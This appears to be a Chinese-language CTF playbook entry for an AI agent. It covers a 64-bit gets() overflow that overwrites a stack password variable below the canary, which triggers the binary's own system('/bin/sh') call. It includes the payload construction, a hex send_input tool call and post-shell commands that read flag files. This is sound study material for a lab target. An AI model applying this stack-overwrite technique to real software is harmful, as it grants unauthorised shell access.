---
id: gets-overwrite-stack-password-bypass-canary
name: gets 溢出覆盖栈上口令局部变量：绕过 canary 走程序自身 system("/bin/sh") 分支
description: canary 挡住 ret2win 时，改溢出覆盖 gets 缓冲区与 check 比较用的栈上口令局部变量，让程序自己调 system("/bin/sh")；口令从 movabs 立即数还原，注意全局 fake_flag 是诱饵。
tags: [pwn, harvested]
stage: search
domain: [pwn]
phase: expert
source: harvested
imported_at: 2026-12-08
---

# gets 溢出覆盖栈上口令局部变量：绕过 canary 走程序自身 system("/bin/sh") 分支

## 触发信号
- 64 位 ELF，`file` 报 PIE，`main` 里有 `mov %fs:0x28,%rax` + 结尾 `xor` 校验 + `__stack_chk_fail` ⇒ Canary 开启；同时 `lea -0xNN(%rbp),%rax` + `call gets@plt`（无长度限制）。
- 缓冲区到 canary 之间还有别的**局部变量**：`movabs $0x...,%rax; mov %rax,-0xM(%rbp)` 两条 8 字节立即数写入 + `movq $0,-0x..(%rbp)` 清零，拼起来正好是一串可打印 ASCII（口令/密钥）。
- 之后 `call check@plt`，check 里 `strlen` + 逐字节比较，相等分支回到 main 执行 `call system@plt`，参数是 `.rodata` 里的 `/bin/sh`。
- 团队按「溢出 → 覆盖 saved rbp + ret → ret2win」推进，发现 canary 在 `rbp-0x8` 必被破坏，于是判定「无解 / 需要泄露 canary」，但程序**没有任何输出原语**。

## 步骤
1. **先画栈布局，别急着算 ret 偏移**。从反汇编读出三个偏移：
   - `gets` 缓冲区：`lea -0x70(%rbp)` → `rbp-0x70`
   - 口令局部变量：`mov %rax,-0x40(%rbp)` → `rbp-0x40`
   - canary：`rbp-0x8`
   于是 `padding = 0x70 - 0x40 = 0x30 (48)` 字节，**只写到口令处就停，绝不碰 canary**。
2. **从 movabs 立即数还原口令**（小端拼接，别手抄）：
   ```python
   import struct
   pw = struct.pack('<Q', 0x665f405f7433756a) + struct.pack('<Q', 0x674031665f336b40)
   print(pw)          # b'ju3t_@_f@k3_f1@g'  (16 字节)
   ```
   若后面还有 `movq $0` / `movw $0` 清零，说明原串是 NUL 结尾的 C 字符串，长度以第一个 `\0` 为准。
3. **确认 check 到底比较谁**（本类题最大的坑）：看 check 里比较操作数的来源。
   - 若 `mov 0x201010(%rip),%rax` 后 `movzbl (%rax,%rcx,1)` ⇒ 比较的是**全局指针指向的内容**（`.data` 里存的是 `.rodata` 地址，`R_X86_64_RELATIVE` 重定位 addend 指向诱饵串）。
   - 若比较的是 `rdi`（main 传进来的 `rbp-0x40`）⇒ 比较的是**栈上局部变量**，也就是步骤 2 还原的那串。
   两者可能同时存在：全局 `fake_flag` 是诱饵（输入它 check 返回 0 → `exit(0)`），真正生效的是栈上那份。
4. **payload = 48 字节填充 + 口令 + `\n`**，总长 65 字节，不含 NUL、不含多余换行：
   ```python
   payload = b'A'*0x30 + pw
   assert len(payload) == 0x40 and b'\n' not in payload
   print(payload.hex())
   ```
   用 `send_input(hex=...)` 投递，避免文本通道对特殊字符的处理差异。
5. **shell 起来后分两次发命令**：第一次只发 payload（`gets` 读到 `\n` 停，返回地址与 canary 原样保留，check 通过 → `system("/bin/sh")`）；第二次发 `id; cat /flag; cat /flag.txt; ls -la /; env | grep -i flag`。
6. **判据**：第二次回显里出现 `/bin/sh: 1: <payload 残留>: not found` 是**正常噪声**（shell 把上一行残留当命令名），`uid=1000(ctf)` 才是 shell 真实存活的证据；flag 以文件为准，`FLAG=not_flag` 这类环境变量是诱饵。

## 证据
- 反汇编：`main` 中 `lea -0x70(%rbp),%rax; call gets@plt`；`movabs $0x665f405f7433756a,%rax; mov %rax,-0x40(%rbp)`；`movabs $0x674031665f336b40,%rax; mov %rax,-0x38(%rbp)`；`call check@plt`；相等分支 `lea 0x954(%rip),%rdi`（`/bin/sh`）+ `call system@plt`。
- `struct.pack` 还原得 `b'ju3t_@_f@k3_f1@g'`，与 `.rodata` 诱饵 `n0t_r3@11y_f1@g` 明显不同。
- 远程：发 `48*'A' + 口令` 后 `id` 返回 `uid=1000(ctf) gid=1000(ctf)`，`cat /flag` 输出真 flag。

## 坑
- **别把 canary 当死路**：canary 只保护「返回地址」，不保护它下面的局部变量。只要目标变量在缓冲区**之后、canary 之前**，就能用溢出改写它，完全不需要泄露 canary。
- **别把全局 fake_flag 当答案**：`.data` 里那个指针指向的诱饵串输入进去只会 `exit(0)`；真正比较的是 main 栈上那份 movabs 拼出来的串。判断依据是 check 里比较操作数来自 `rdi` 还是 `(%rax)`。
- **别多写 8 字节 saved rbp**：payload 到口令末尾就停，多写会踩 canary 或让 `strlen` 越界读到垃圾导致比较失败。
- **首次 `[no output]` 不是失败**：`system("/bin/sh")` 成功时 shell 静默等 stdin，不打印任何东西；必须再发一条命令（`id`）来确认。
- **PIE 不影响本路线**：走的是程序自身逻辑分支，不需要任何地址泄露或 ROP 链。
